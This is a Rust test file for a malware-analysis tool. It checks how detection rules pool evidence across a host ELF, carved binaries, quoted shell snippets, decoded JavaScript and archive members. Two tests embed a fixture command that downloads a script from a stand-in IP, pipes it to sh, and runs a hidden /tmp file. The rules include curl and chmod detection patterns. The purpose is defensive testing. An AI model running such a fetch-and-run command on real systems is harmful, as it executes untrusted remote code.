//! `scope: file` pools a file with its anonymous embedded leaves.
//!
//! A binary carved from a host's own bytes (`host##elf@0x5a6c`) or a code
//! string it quotes (`host##shell@0x5a85`) is analyzed as a leaf of its own,
//! but it is still the host file, as a decoded layer is. A dropper
//! rule that needs the host's own facts and the carried library's must fire
//! under `scope: file`, and its `near_bytes` measures in the host's bytes. A
//! leaf's file-scoped `unless:` sees the host's context too, and a leaf knows
//! the type of the file it is part of (`parent.type`).
//! An archive member knows its archive's type the same way, and so does
//! a part of a document (an Outlook attachment); each also knows it is a
//! named member (`file.member`), which a carved or quoted leaf is not.
//! `scope: leaf` keeps each leaf a unit of its own, and two files that merely
//! ship together in an archive are joined only by `scope: archive`.
use sha2::{Digest, Sha256};
use std::path::Path;
use std::process::Command;

const TRAITS: &str = r#"
defaults:
  for: [elf]
  platforms: [linux]
  conf: 1.0
traits:
  - id: carries-elf
    desc: Host carries an embedded ELF image
    crit: notable
    if: {type: value, path: "binary.embedded[*].kind", exact: elf}
  - id: linux-osabi
    desc: ELF declares the Linux OS ABI
    crit: notable
    if: {type: value, path: elf.osabi, exact: linux}
  - id: host-marker
    desc: ELF carries the host marker bytes
    crit: notable
    if: {type: raw, substr: HOSTMARK, section: overlay}
  - id: quoted-curl
    desc: Shell snippet fetches with curl
    for: [shell]
    crit: notable
    if: {type: text, substr: "curl -fsSL"}
  - id: quoted-chmod
    desc: Shell snippet marks a file executable
    for: [shell]
    crit: notable
    if: {type: text, substr: "chmod +x"}
  - id: carve-in-elf
    desc: Leaf is part of an ELF file
    for: [elf, shell]
    crit: notable
    if: {type: value, path: parent.type, exact: elf}
  - id: member-of-tar
    desc: File is a member of a tar archive
    crit: notable
    if: {type: value, path: parent.type, exact: tar}
  - id: quoted-curl-demoted
    desc: Quoted fetch the host marks as a fixture
    for: [shell]
    crit: suspicious
    if: {type: text, substr: "curl -fsSL"}
    downgrade:
      any:
        - id: host-marker
  - id: quoted-chmod-unless-host
    desc: Quoted chmod the host withdraws
    for: [shell]
    crit: notable
    if: {type: text, substr: "chmod +x"}
    unless:
      - id: host-marker
  - id: named-member
    desc: File is a named member of its parent
    for: [elf, shell]
    crit: notable
    if: {type: value, path: file.member, exists: true}
  - id: member-of-ole
    desc: Script is a part of an OLE compound file
    for: [shell]
    crit: notable
    if: {type: value, path: parent.type, exact: ole}
  - id: pooled-carve-note
    desc: Host carries an ELF no file rule pooled
    crit: notable
    if: {type: value, path: "binary.embedded[*].kind", exact: elf}
    unless:
      - id: file-pools-carve
composite_rules:
  - id: file-pools-carve
    desc: Host fact and carved-library fact in one file
    crit: suspicious
    scope: file
    all:
      - id: carries-elf
      - id: linux-osabi
  - id: leaf-keeps-carve-apart
    desc: Host fact and carved-library fact in one leaf
    crit: suspicious
    scope: leaf
    all:
      - id: carries-elf
      - id: linux-osabi
  - id: archive-pools-members
    desc: Host fact and sibling-member fact in one archive
    for: [elf, tar]
    crit: suspicious
    scope: archive
    all:
      - id: carries-elf
      - id: linux-osabi
  - id: file-marker-near-curl
    desc: Host marker within 32 bytes of quoted curl
    crit: suspicious
    scope: file
    near_bytes: 32
    all:
      - id: host-marker
      - id: quoted-curl
  - id: file-marker-near-chmod
    desc: Host marker within 32 bytes of quoted chmod
    crit: suspicious
    scope: file
    near_bytes: 32
    all:
      - id: host-marker
      - id: quoted-chmod
  - id: quoted-fetch-and-run
    desc: Quoted snippet fetches and marks a file executable
    for: [shell]
    crit: suspicious
    all:
      - id: quoted-curl
      - id: quoted-chmod
    unless:
      - id: host-marker
  - id: quoted-fetch-and-run-in-leaf
    desc: Quoted snippet fetches and marks executable, leaf only
    for: [shell]
    crit: suspicious
    scope: leaf
    all:
      - id: quoted-curl
      - id: quoted-chmod
    unless:
      - id: host-marker
  - id: file-pools-withdrawn-quote
    desc: Host composite on a quoted leg the host withdraws
    crit: suspicious
    scope: file
    all:
      - id: quoted-chmod-unless-host
  - id: leaf-marker-near-curl
    desc: Host marker and quoted curl in one leaf
    for: [elf, shell]
    crit: suspicious
    scope: leaf
    near_bytes: 32
    all:
      - id: host-marker
      - id: quoted-curl
"#;

/// `tests/fixtures/test.elf` (OS ABI `sysv`) and a copy declaring `linux`.
fn host_and_linux_copy() -> (Vec<u8>, Vec<u8>) {
    let host = std::fs::read(concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/tests/fixtures/test.elf"
    ))
    .expect("test.elf fixture");
    let mut linux = host.clone();
    linux[7] = 3; // EI_OSABI: ELFOSABI_LINUX
    (host, linux)
}

/// Each analyzed file's path and the local ids of its traits.
fn analyze(rules: &Path, target: &Path) -> Vec<(String, Vec<String>)> {
    analyze_with_crit(rules, target)
        .into_iter()
        .map(|(path, traits)| (path, traits.into_iter().map(|(id, _)| id).collect()))
        .collect()
}

/// Each analyzed file's path and the local ids and crits of its traits.
fn analyze_with_crit(rules: &Path, target: &Path) -> Vec<(String, Vec<(String, u64)>)> {
    let output = Command::new(env!("CARGO_BIN_EXE_cleave"))
        .env("CLEAVE_TRAITS_DIR", rules)
        .env("CLEAVE_SKIP_CACHE", "1")
        .env("FILEFACTS_CACHE", "0")
        .env("STNG_STRING_CACHE", "0")
        .env("CLEAVE_NO_UPDATE_CHECK", "1")
        .args(["--disable", "yara,upx", "--format", "json", "analyze"])
        .arg(target)
        .output()
        .unwrap();
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    let report: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    report["files"]
        .as_array()
        .unwrap()
        .iter()
        .map(|file| {
            let ids = file["traits"]
                .as_array()
                .into_iter()
                .flatten()
                .filter_map(|t| Some((t["id"].as_str()?, t["crit"].as_u64()?)))
                .map(|(id, crit)| (id.rsplit("::").next().unwrap_or(id).to_string(), crit))
                .collect();
            (file["path"].as_str().unwrap_or_default().to_string(), ids)
        })
        .collect()
}

fn rules_dir(root: &Path) -> std::path::PathBuf {
    let rules = root.join("rules/micro-behaviors/data/embedded-scope");
    std::fs::create_dir_all(&rules).unwrap();
    std::fs::write(rules.join("traits.yaml"), TRAITS).unwrap();
    root.join("rules")
}

fn ids_of(files: &[(String, Vec<String>)], pick: impl Fn(&str) -> bool) -> Vec<&str> {
    files
        .iter()
        .filter(|(path, _)| pick(path))
        .flat_map(|(_, ids)| ids.iter().map(String::as_str))
        .collect()
}

#[test]
fn file_scope_pools_an_anonymous_embedded_carve_but_leaf_does_not() {
    let dir = tempfile::tempdir().unwrap();
    let rules = rules_dir(dir.path());
    let (host, linux) = host_and_linux_copy();
    let dropper = dir.path().join("dropper.elf");
    std::fs::write(&dropper, [host, linux].concat()).unwrap();

    let files = analyze(&rules, &dropper);
    let carve = ids_of(&files, |p| p.contains("##elf@"));
    assert!(carve.contains(&"linux-osabi"), "carve leg: {files:?}");
    assert!(
        !carve.contains(&"carries-elf"),
        "host leg leaked into carve: {files:?}"
    );

    assert!(
        carve.contains(&"carve-in-elf"),
        "carve knows its parent: {files:?}"
    );
    assert!(
        ids_of(&files, |_| true)
            .iter()
            .all(|id| *id != "member-of-tar"),
        "a lone file has no archive: {files:?}"
    );
    assert!(
        ids_of(&files, |_| true)
            .iter()
            .all(|id| *id != "named-member"),
        "neither a host nor its carve is a member: {files:?}"
    );

    let host_ids = ids_of(&files, |p| !p.contains("##"));
    assert!(host_ids.contains(&"file-pools-carve"), "{files:?}");
    assert!(!host_ids.contains(&"leaf-keeps-carve-apart"), "{files:?}");
    assert!(!carve.contains(&"leaf-keeps-carve-apart"), "{files:?}");
    // `pooled-carve-note` is withdrawn once `file-pools-carve` exists. That
    // re-check must still count the carve's leg, or it strikes the composite.
    assert!(!host_ids.contains(&"pooled-carve-note"), "{files:?}");
}

#[test]
fn file_scope_pools_an_anonymous_carve_inside_an_archive_member() {
    let dir = tempfile::tempdir().unwrap();
    let rules = rules_dir(dir.path());
    let (host, linux) = host_and_linux_copy();
    let dropper = [host, linux].concat();
    let archive_path = dir.path().join("dropper.tar");
    let mut archive = tar::Builder::new(std::fs::File::create(&archive_path).unwrap());
    let mut header = tar::Header::new_gnu();
    header.set_size(dropper.len() as u64);
    header.set_mode(0o755);
    header.set_cksum();
    archive
        .append_data(&mut header, "dropper.elf", dropper.as_slice())
        .unwrap();
    archive.finish().unwrap();
    drop(archive);

    let files = analyze(&rules, &archive_path);
    let member = ids_of(&files, |p| p.ends_with("!!dropper.elf"));
    assert!(member.contains(&"file-pools-carve"), "{files:?}");
}

#[test]
fn file_scope_does_not_pool_named_archive_members() {
    let dir = tempfile::tempdir().unwrap();
    let rules = rules_dir(dir.path());
    let (host, linux) = host_and_linux_copy();
    let carrier = [host.clone(), host].concat();
    let archive_path = dir.path().join("members.tar");
    let mut archive = tar::Builder::new(std::fs::File::create(&archive_path).unwrap());
    for (name, body) in [("carrier.elf", &carrier), ("linux.elf", &linux)] {
        let mut header = tar::Header::new_gnu();
        header.set_size(body.len() as u64);
        header.set_mode(0o755);
        header.set_cksum();
        archive
            .append_data(&mut header, name, body.as_slice())
            .unwrap();
    }
    archive.finish().unwrap();
    drop(archive);

    let files = analyze(&rules, &archive_path);
    for name in ["!!carrier.elf", "!!linux.elf"] {
        assert!(
            ids_of(&files, |p| p.ends_with(name)).contains(&"member-of-tar"),
            "{name} knows its archive: {files:?}"
        );
        assert!(
            ids_of(&files, |p| p.ends_with(name)).contains(&"named-member"),
            "{name} knows it is a member: {files:?}"
        );
    }
    let all = ids_of(&files, |_| true);
    assert!(all.contains(&"carries-elf"), "{files:?}");
    assert!(all.contains(&"linux-osabi"), "{files:?}");
    assert!(
        !all.contains(&"file-pools-carve"),
        "named members pooled: {files:?}"
    );
    assert!(all.contains(&"archive-pools-members"), "{files:?}");
}

#[test]
fn file_scope_measures_near_bytes_across_a_quoted_leaf_in_host_bytes() {
    let dir = tempfile::tempdir().unwrap();
    let rules = rules_dir(dir.path());
    let (host, _) = host_and_linux_copy();
    // The marker sits 9 bytes before the quoted command; `chmod` is 57 past it.
    let quoted = b"curl -fsSL http://203.0.113.5/install.sh | sh; chmod +x /tmp/.x && /tmp/.x";
    let mut bytes = host;
    bytes.extend_from_slice(&[0; 16]);
    bytes.extend_from_slice(b"HOSTMARK\0");
    bytes.extend_from_slice(quoted);
    bytes.extend_from_slice(&[0; 16]);
    let carrier = dir.path().join("carrier.elf");
    std::fs::write(&carrier, bytes).unwrap();

    let files = analyze(&rules, &carrier);
    let quoted_leaf = ids_of(&files, |p| p.contains("##shell@"));
    assert!(
        quoted_leaf.contains(&"quoted-curl"),
        "quoted leaf: {files:?}"
    );
    assert!(
        quoted_leaf.contains(&"carve-in-elf"),
        "quoted leaf knows its parent: {files:?}"
    );
    assert!(
        !quoted_leaf.contains(&"named-member"),
        "a quote is not a member: {files:?}"
    );
    // The host's marker withdraws the leaf's file-scoped claim, not its
    // leaf-scoped one.
    assert!(!quoted_leaf.contains(&"quoted-fetch-and-run"), "{files:?}");
    assert!(
        quoted_leaf.contains(&"quoted-fetch-and-run-in-leaf"),
        "{files:?}"
    );

    let host_ids = ids_of(&files, |p| !p.contains("##"));
    // A host composite loses a leg its leaf withdrew under the host's
    // context, as a composite of the leaf does.
    assert!(
        !host_ids.contains(&"file-pools-withdrawn-quote"),
        "host kept a withdrawn leaf leg: {files:?}"
    );
    assert!(host_ids.contains(&"file-marker-near-curl"), "{files:?}");
    assert!(!host_ids.contains(&"file-marker-near-chmod"), "{files:?}");
    let all = ids_of(&files, |_| true);
    assert!(!all.contains(&"leaf-marker-near-curl"), "{files:?}");
}

/// A decoded leaf's bytes do not map back to its host, so its evidence has no
/// position there: two legs it holds are near only where the leaf says so.
#[test]
fn near_bytes_inside_a_decoded_leaf_is_measured_in_the_leaf() {
    const RULES: &str = r#"
defaults:
  for: [javascript]
  platforms: [unix, windows]
  conf: 1.0
traits:
  - id: logs-browser
    desc: Logs the decoded browser name
    crit: notable
    if: {type: text, substr: 'log("Chrome")'}
  - id: warns-profile
    desc: Warns with the decoded profile directory
    crit: notable
    if: {type: text, substr: 'warn("User Data")'}
composite_rules:
  - id: decoded-calls-nearby
    desc: Both decoded calls within 32 bytes
    crit: suspicious
    near_bytes: 32
    all:
      - id: logs-browser
      - id: warns-profile
"#;
    // A string table cleave reduces to a `##js-constant-string-table` leaf;
    // only the leaf holds the decoded calls.
    let script = |gap: &str| {
        format!(
            r#"
function table() {{
  const values = ['11a', '22b', 'Chrome', 'User Data', 'chrome.e', 'x5', 'x6', 'x7', 'x8', 'x9', 'x10', 'x11', 'x12', 'x13', 'x14', 'x15', 'x16', 'x17', 'x18', 'x19'];
  table = function() {{ return values; }};
  return table();
}}
function decode(i) {{ i = i - 16; const values = table(); let value = values[i]; return value; }}
(function(t, expected) {{
  const values = t();
  while (!![]) {{ try {{ const result = parseInt(decode(16)); if (result === expected) break; else values.push(values.shift()); }} catch (e) {{ values.push(values.shift()); }} }}
}})(table, 22);
console.log(decode(17));{gap}console.warn(decode(18));
console.info(decode(19));
"#
        )
    };
    let dir = tempfile::tempdir().unwrap();
    let rules = dir.path().join("rules/micro-behaviors/data/decoded-scope");
    std::fs::create_dir_all(&rules).unwrap();
    std::fs::write(rules.join("traits.yaml"), RULES).unwrap();
    let rules = dir.path().join("rules");

    let near = dir.path().join("near.js");
    std::fs::write(&near, script(" ")).unwrap();
    let files = analyze(&rules, &near);
    let leaf = ids_of(&files, |p| p.contains("##js-constant-string-table"));
    assert!(leaf.contains(&"decoded-calls-nearby"), "{files:?}");

    let far = dir.path().join("far.js");
    std::fs::write(&far, script(&format!("\n/*{}*/\n", "-".repeat(200)))).unwrap();
    let files = analyze(&rules, &far);
    let all = ids_of(&files, |_| true);
    assert!(all.contains(&"logs-browser"), "{files:?}");
    assert!(all.contains(&"warns-profile"), "{files:?}");
    assert!(
        !all.contains(&"decoded-calls-nearby"),
        "host joined decoded legs 200 bytes apart: {files:?}"
    );
}

#[test]
fn an_outlook_attachment_knows_its_message() {
    use std::io::Write;
    let dir = tempfile::tempdir().unwrap();
    let rules = rules_dir(dir.path());
    let utf16 = |s: &str| -> Vec<u8> {
        s.encode_utf16()
            .chain(std::iter::once(0))
            .flat_map(u16::to_le_bytes)
            .collect()
    };
    let attach = "/__attach_version1.0_#00000000";
    let mut msg = cfb::CompoundFile::create(std::io::Cursor::new(Vec::new())).unwrap();
    msg.create_storage(attach).unwrap();
    for (stream, body) in [
        ("/__substg1.0_0037001F".to_owned(), utf16("subject")),
        (
            format!("{attach}/__substg1.0_37010102"),
            b"#!/bin/sh\necho hi\n".to_vec(),
        ),
        (format!("{attach}/__substg1.0_3707001F"), utf16("run.sh")),
    ] {
        msg.create_stream(&stream)
            .unwrap()
            .write_all(&body)
            .unwrap();
    }
    msg.flush().unwrap();
    let path = dir.path().join("mail.msg");
    std::fs::write(&path, msg.into_inner().into_inner()).unwrap();

    let files = analyze(&rules, &path);
    let attachment = ids_of(&files, |p| p.ends_with("!!run.sh"));
    assert!(
        attachment.contains(&"member-of-ole"),
        "attachment knows its message: {files:?}"
    );
    assert!(
        attachment.contains(&"named-member"),
        "attachment knows it is a member: {files:?}"
    );
}

/// A quoted leaf is part of its host file, so the host's facts demote the
/// leaf's finding as they withdraw it: a test's quoted fixture is judged with
/// the test around it, here and wherever the leaf's finding is lifted.
#[test]
fn a_hosts_facts_demote_its_quoted_leaf() {
    let dir = tempfile::tempdir().unwrap();
    let rules = rules_dir(dir.path());
    let (host, _) = host_and_linux_copy();
    let mut bytes = host;
    bytes.extend_from_slice(&[0; 16]);
    bytes.extend_from_slice(b"HOSTMARK\0");
    bytes.extend_from_slice(
        b"curl -fsSL http://203.0.113.5/install.sh | sh; chmod +x /tmp/.x && /tmp/.x",
    );
    bytes.extend_from_slice(&[0; 16]);
    let carrier = dir.path().join("carrier.elf");
    std::fs::write(&carrier, bytes).unwrap();

    let files = analyze_with_crit(&rules, &carrier);
    let demoted: Vec<(&str, u64)> = files
        .iter()
        .flat_map(|(path, traits)| {
            traits
                .iter()
                .map(move |(id, crit)| (path.as_str(), id, *crit))
        })
        .filter(|(_, id, _)| *id == "quoted-curl-demoted")
        .map(|(path, _, crit)| (path, crit))
        .collect();
    assert!(
        !demoted.is_empty(),
        "quoted leaf finding missing: {files:?}"
    );
    assert!(
        demoted.iter().all(|(_, crit)| *crit < 4),
        "host marker did not demote the quoted leaf: {demoted:?}"
    );
}

/// `file.sha256` names one exact file, and an archive-scoped downgrade joins
/// that fact with the member's path.
#[test]
fn file_sha256_names_one_member_for_an_archive_downgrade() {
    let dir = tempfile::tempdir().unwrap();
    let (host, linux) = host_and_linux_copy();
    let digest = hex::encode(Sha256::digest(&linux));
    let rules = dir.path().join("rules");
    let traits = rules.join("micro-behaviors/data/known-file/traits.yaml");
    std::fs::create_dir_all(traits.parent().unwrap()).unwrap();
    std::fs::write(
        &traits,
        format!(
            r#"
defaults:
  for: [elf]
  platforms: [linux]
  conf: 1.0
traits:
  - id: known-build
    desc: File is the one known build
    crit: notable
    if: {{type: value, path: file.sha256, exact: {digest}}}
  - id: declares-abi
    desc: ELF declares its OS ABI
    crit: suspicious
    if: {{type: value, path: elf.osabi, exists: true}}
    downgrade:
      scope: archive
      all:
        - id: known-build
        - type: path
          regex: 'known\.elf$'
"#
        ),
    )
    .unwrap();
    let archive_path = dir.path().join("members.tar");
    let mut archive = tar::Builder::new(std::fs::File::create(&archive_path).unwrap());
    for (name, body) in [("other.elf", &host), ("known.elf", &linux)] {
        let mut header = tar::Header::new_gnu();
        header.set_size(body.len() as u64);
        header.set_mode(0o755);
        header.set_cksum();
        archive
            .append_data(&mut header, name, body.as_slice())
            .unwrap();
    }
    archive.finish().unwrap();
    drop(archive);

    let files = analyze_with_crit(&rules, &archive_path);
    let crit = |member: &str, id: &str| {
        files
            .iter()
            .filter(|(path, _)| path.ends_with(member))
            .flat_map(|(_, traits)| traits)
            .find_map(|(name, crit)| (name == id).then_some(*crit))
    };
    assert_eq!(crit("!!known.elf", "known-build"), Some(3), "{files:?}");
    assert_eq!(crit("!!other.elf", "known-build"), None, "{files:?}");
    assert_eq!(crit("!!known.elf", "declares-abi"), Some(3), "{files:?}");
    assert_eq!(crit("!!other.elf", "declares-abi"), Some(4), "{files:?}");

    // An archive is a file as well, and is evaluated on its own path.
    let tar_digest = hex::encode(Sha256::digest(std::fs::read(&archive_path).unwrap()));
    std::fs::write(
        &traits,
        format!(
            r#"
defaults:
  for: [tar]
  platforms: [linux]
  conf: 1.0
traits:
  - id: known-archive
    desc: File is the one known archive
    crit: notable
    if: {{type: value, path: file.sha256, exact: {tar_digest}}}
"#
        ),
    )
    .unwrap();
    let files = analyze(&rules, &archive_path);
    assert!(
        files.iter().any(|(path, ids)| path.ends_with("members.tar")
            && ids.iter().any(|id| id == "known-archive")),
        "{files:?}"
    );
}
